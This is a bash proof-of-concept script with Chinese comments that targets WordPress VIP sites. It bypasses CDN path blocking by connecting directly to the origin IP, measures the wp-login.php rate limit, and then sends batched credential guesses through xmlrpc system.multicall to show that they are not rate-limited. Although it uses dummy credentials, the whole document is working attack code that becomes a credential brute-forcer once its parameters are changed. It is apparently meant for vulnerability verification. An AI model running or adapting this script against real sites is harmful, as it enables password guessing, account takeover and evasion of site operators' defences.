#!/usr/bin/env bash
# WordPress VIP：边缘屏蔽 wp-login/xmlrpc → 源站直连绕过；wp-login 限速而 xmlrpc system.multicall 无限速
# 用法：DOMAIN=example.com ORIGIN=192.0.66.23 bash wp_vip_xmlrpc_ratelimit_bypass.sh
# 说明：--connect-to 保持 SNI 与原域名 Host；--noproxy '*' 防止本机代理把请求拉回 CDN。
#       请只使用不存在/低价值账号做验证。

set -u
DOMAIN="${DOMAIN:?请设置 DOMAIN}"
ORIGIN="${ORIGIN:?请设置 ORIGIN（WP VIP 源站 IP）}"
UP="${UP:-zz_probe_$(date +%s)}"       # 不存在的用户名
PW="${PW:-definitely_wrong_pw_$$}"     # 必然错误的口令
N="${N:-10}"                            # multicall 请求数
PER="${PER:-3}"                         # 每请求凭据组数

CURL=(curl -sS -k --noproxy '*' --max-time 25)

hr(){ printf '%s\n' "----------------------------------------------------------------"; }

hr; echo "[1] 边缘基线（应被 CDN 按路径拦截）"
"${CURL[@]}" -o /dev/null -w 'edge /wp-login.php  -> %{http_code} %{size_download}B\n' "https://${DOMAIN}/wp-login.php"
"${CURL[@]}" -o /dev/null -w 'edge /xmlrpc.php    -> %{http_code} %{size_download}B\n' "https://${DOMAIN}/xmlrpc.php"

hr; echo "[2] 源站直连对照（Host/SNI 保持真实域名）"
"${CURL[@]}" --connect-to "${DOMAIN}:443:${ORIGIN}:443" \
  -o /tmp/origin_login.$$ -w 'origin /wp-login.php -> %{http_code} %{size_download}B\n' \
  "https://${DOMAIN}/wp-login.php"
grep -o '<title>[^<]*</title>' /tmp/origin_login.$$ 2>/dev/null || true

LIST='<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>'
"${CURL[@]}" --connect-to "${DOMAIN}:443:${ORIGIN}:443" -H 'Content-Type: text/xml' \
  -o /tmp/origin_methods.$$ -w 'origin system.listMethods -> %{http_code} %{size_download}B\n' \
  --data "$LIST" "https://${DOMAIN}/xmlrpc.php"
echo -n '方法数: '; grep -o '<methodName>' /tmp/origin_methods.$$ | wc -l
grep -q 'system.multicall' /tmp/origin_methods.$$ \
  && echo 'system.multicall: YES' || echo 'system.multicall: NO（本条不适用，停止）'

hr; echo "[3] wp-login 限速基线：连续错误 POST（观察何时出现 login limit）"
for i in $(seq 1 $((N+2))); do
  "${CURL[@]}" --connect-to "${DOMAIN}:443:${ORIGIN}:443" \
    -o /tmp/wpl.$$ -w "  #${i} -> %{http_code} %{size_download}B " \
    --data-urlencode "log=${UP}" --data-urlencode "pwd=${PW}" \
    --data 'wp-submit=Log+In&testcookie=1' \
    "https://${DOMAIN}/wp-login.php"
  if grep -q 'exceeded the login limit' /tmp/wpl.$$; then
    echo '[限速已触发]'
  else
    echo
  fi
done
echo '（限速后立即 GET /wp-login.php 仍应 200：说明只限 POST 计数，不是 IP 封禁）'
"${CURL[@]}" --connect-to "${DOMAIN}:443:${ORIGIN}:443" -o /dev/null \
  -w 'origin GET /wp-login.php -> %{http_code} %{size_download}B\n' "https://${DOMAIN}/wp-login.php"

hr; echo "[4] 绕过验证：同一时段 xmlrpc system.multicall 批量凭据（${N} 请求 × ${PER} 组）"
build_multicall(){
  local body='<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName><params><param><value><array><data>'
  local k=0
  while [ $k -lt "$PER" ]; do
    body+="<value><struct><member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member><member><name>params</name><value><array><data><value><array><data><value><string>${UP}${k}</string></value><value><string>${PW}${k}</string></value></data></array></value></data></array></value></member></struct></value>"
    k=$((k+1))
  done
  body+='</data></array></value></param></params></methodCall>'
  printf '%s' "$body"
}
BODY="$(build_multicall)"
for i in $(seq 1 "$N"); do
  "${CURL[@]}" --connect-to "${DOMAIN}:443:${ORIGIN}:443" -H 'Content-Type: text/xml' \
    -o /tmp/mc.$$ -w "  req#${i} -> %{http_code} %{size_download}B %{time_total}s" \
    --data "$BODY" "https://${DOMAIN}/xmlrpc.php"
  if grep -q 'exceeded the login limit\|Too Many Requests' /tmp/mc.$$; then
    echo '  [!] 出现限速'
  elif grep -q 'faultCode' /tmp/mc.$$; then
    echo '  [faultCode=正常失败回执，无限流]'
  else
    echo '  [?] 无 faultCode，检查响应'
  fi
done

hr
echo '判据（全部成立=限速绕过成立）：'
echo '  1) 边缘 /wp-login.php、/xmlrpc.php 为 CDN 404 拦截页，而源站直连同一路径 200；'
echo '  2) 源站 wp-login 连续错误 POST 在第 ~11 次出现 "You have exceeded the login limit"，GET 仍 200；'
echo '  3) 同一时段 xmlrpc system.multicall 全部 200、每条 faultCode=403 "Incorrect username or password."、无 429/无限流、耗时稳定。'
rm -f /tmp/origin_login.$$ /tmp/origin_methods.$$ /tmp/wpl.$$ /tmp/mc.$$
